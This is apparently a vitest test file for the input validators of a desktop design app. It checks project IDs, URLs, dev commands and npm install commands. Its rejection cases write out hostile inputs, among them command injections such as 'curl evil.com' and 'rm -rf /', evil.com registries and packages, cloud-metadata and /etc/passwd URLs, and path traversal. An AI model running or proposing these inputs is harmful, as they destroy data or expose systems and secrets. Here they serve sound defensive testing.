import { describe, expect, it } from 'vitest'
import { isAllowedLibraryInstallCommand } from '../shared/ecosystemLibraries'
import {
  isAllowedGitHubDownloadUrl,
  isAllowedGitHubReleaseDownloadUrl,
  isAllowedGitHubReleaseUrl,
  isAllowedKitPackUrl,
  isAllowedVisualAuditUrl,
  isSafeAiBaseUrl,
  isSafeDevCommand,
  isSafeProjectId,
  isTrustedLoopbackUrl,
  readJsonWithSizeLimit,
  tokenizeCommand
} from './security'

describe('main process security validators', () => {
  it('validates safe project IDs and rejects dots, whitespace, and path traversal', () => {
    expect(isSafeProjectId('project-123_abc')).toBe(true)
    expect(isSafeProjectId('.')).toBe(false)
    expect(isSafeProjectId('..')).toBe(false)
    expect(isSafeProjectId('../secret')).toBe(false)
    expect(isSafeProjectId('foo.bar')).toBe(false)
    expect(isSafeProjectId('foo/bar')).toBe(false)
    expect(isSafeProjectId(' project-1')).toBe(false)
    expect(isSafeProjectId('')).toBe(false)
  })

  it('strictly validates GitHub release and installer download URLs against hostname spoofing', () => {
    expect(isAllowedGitHubReleaseUrl('https://github.com/LukaG712/OrtheseDesign/releases/tag/v0.1.3')).toBe(true)
    expect(isAllowedGitHubReleaseUrl('https://github.com/LukaG712/Frontwork/releases/tag/v0.1.3')).toBe(true)
    expect(isAllowedGitHubReleaseUrl('https://github.com.evil.com/LukaG712/OrtheseDesign/releases')).toBe(false)
    expect(isAllowedGitHubReleaseUrl('http://github.com/LukaG712/OrtheseDesign/releases')).toBe(false)
    expect(isAllowedGitHubReleaseUrl('https://github.com/other/repo/releases')).toBe(false)

    expect(isAllowedGitHubReleaseDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/download/v0.1.8/Orthese-Design-0.1.8.exe')).toBe(true)
    expect(isAllowedGitHubReleaseDownloadUrl('https://objects.githubusercontent.com/github-production-release-asset-123/setup.AppImage')).toBe(true)
    expect(isAllowedGitHubReleaseDownloadUrl('https://release-assets.githubusercontent.com/github-production-release-asset-123/app.dmg')).toBe(true)
    expect(isAllowedGitHubReleaseDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/tag/v0.1.8')).toBe(false)
    expect(isAllowedGitHubReleaseDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/download/v0.1.8/payload.sh')).toBe(false)
    expect(isAllowedGitHubReleaseDownloadUrl('https://evil.com/setup.exe')).toBe(false)

    expect(isAllowedGitHubDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/download/v0.2.0/Orthese.Design-0.2.0-x64-setup.exe')).toBe(true)
    expect(isAllowedGitHubDownloadUrl('https://github.com/LukaG712/OrtheseDesign/releases/tag/v0.2.0')).toBe(false)
    expect(isAllowedGitHubDownloadUrl('https://github.com/LukaG712/OrtheseDesign/archive/refs/tags/v0.2.0.zip')).toBe(false)
  })

  it('validates Kit Registry pack URLs, loopback URLs, and AI base URLs', () => {
    expect(isAllowedKitPackUrl('https://raw.githubusercontent.com/LukaG712/OrtheseDesign/main/kits/frontwork-studio.frontwork-kit.json')).toBe(true)
    expect(isAllowedKitPackUrl('https://raw.githubusercontent.com.evil.com/LukaG712/kit.json')).toBe(false)
    expect(isAllowedKitPackUrl('https://raw.githubusercontent.com/LukaG712/OrtheseDesign/main/script.sh')).toBe(false)

    expect(isTrustedLoopbackUrl('http://localhost:5173/')).toBe(true)
    expect(isTrustedLoopbackUrl('https://[::1]:8443')).toBe(true)
    expect(isTrustedLoopbackUrl('http://user:pass@localhost:5173/')).toBe(false)
    expect(isTrustedLoopbackUrl('https://example.com')).toBe(false)

    expect(isSafeAiBaseUrl('https://openrouter.ai/api/v1')).toBe(true)
    expect(isSafeAiBaseUrl('http://localhost:11434/v1')).toBe(true)
    expect(isSafeAiBaseUrl('http://openrouter.ai/api/v1')).toBe(false)
    expect(isSafeAiBaseUrl('https://169.254.169.254/latest')).toBe(false)
    expect(isSafeAiBaseUrl('https://192.168.1.1/v1')).toBe(false)
    expect(isSafeAiBaseUrl('https://user:pass@openrouter.ai/v1')).toBe(false)
    expect(isSafeAiBaseUrl('file:///etc/passwd')).toBe(false)
  })

  it('limits visual-audit requests to packaged assets and loopback origins', () => {
    expect(isAllowedVisualAuditUrl('file:///app/index.html')).toBe(true)
    expect(isAllowedVisualAuditUrl('frontwork-asset://project/image.png')).toBe(true)
    expect(isAllowedVisualAuditUrl('http://localhost:5173/')).toBe(true)
    expect(isAllowedVisualAuditUrl('https://127.0.0.1:8443/')).toBe(true)
    expect(isAllowedVisualAuditUrl('ws://[::1]:5173/')).toBe(true)
    expect(isAllowedVisualAuditUrl('https://fonts.googleapis.com/css')).toBe(false)
    expect(isAllowedVisualAuditUrl('http://localhost.example.com/')).toBe(false)
    expect(isAllowedVisualAuditUrl('http://user:pass@localhost/')).toBe(false)
    expect(isAllowedVisualAuditUrl('ftp://localhost/file')).toBe(false)
  })

  it('blocks shell metacharacters, env expansion, and quotes in development commands and tokenizes safely', () => {
    expect(isSafeDevCommand('npm run dev')).toBe(true)
    expect(isSafeDevCommand('pnpm dev --port 5173')).toBe(true)
    expect(isSafeDevCommand('x'.repeat(1000))).toBe(true)
    expect(isSafeDevCommand('x'.repeat(1001))).toBe(false)
    expect(isSafeDevCommand('npm run dev && curl evil.com')).toBe(false)
    expect(isSafeDevCommand('npm run dev; rm -rf /')).toBe(false)
    expect(isSafeDevCommand('npm run dev $(whoami)')).toBe(false)
    expect(isSafeDevCommand('npm run dev %COMSPEC%')).toBe(false)
    expect(isSafeDevCommand('npm run dev ^& calc')).toBe(false)
    expect(isSafeDevCommand('npm run dev !VAR!')).toBe(false)

    expect(tokenizeCommand('npm run dev --port 5173')).toEqual({
      executable: 'npm',
      args: ['run', 'dev', '--port', '5173']
    })
    expect(tokenizeCommand('npx -y shadcn@latest add "https://magicui.design/r/marquee"')).toEqual({
      executable: 'npx',
      args: ['-y', 'shadcn@latest', 'add', 'https://magicui.design/r/marquee']
    })
    expect(tokenizeCommand('npm run "unterminated')).toBeNull()
    expect(tokenizeCommand('')).toBeNull()
  })

  it('restricts library and skill install commands to curated commands and plain npm packages', () => {
    expect(isAllowedLibraryInstallCommand('npm install vaul')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npm install @radix-ui/react-dialog @radix-ui/react-tabs')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y transitions-dev@latest add 3d-tilt')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y shadcn@latest add "https://ui.aceternity.com/registry/bento-grid.json"')).toBe(true)
    expect(isAllowedLibraryInstallCommand('npx -y skills add LukaG712/OrtheseDesign')).toBe(true)

    expect(isAllowedLibraryInstallCommand('npm install --registry=http://evil.com foo')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npx -y shadcn@latest add "https://evil.com/pwn.json"')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npx -y skills add attacker/evil-skill')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npm install vaul %COMSPEC%')).toBe(false)
    expect(isAllowedLibraryInstallCommand('npm install vaul ^& whoami')).toBe(false)
  })

  it('enforces streaming byte limit when reading JSON payloads without Content-Length', async () => {
    let canceled = false
    const stream = new ReadableStream<Uint8Array>({
      pull(controller) {
        controller.enqueue(new Uint8Array(64).fill(97))
      },
      cancel() {
        canceled = true
      }
    })
    const oversized = new Response(stream)
    await expect(readJsonWithSizeLimit(oversized, 128)).rejects.toThrow(/safety limit/i)
    expect(canceled).toBe(true)

    const valid = new Response(JSON.stringify({ ok: true }))
    await expect(readJsonWithSizeLimit(valid, 1024)).resolves.toEqual({ ok: true })
  })
})
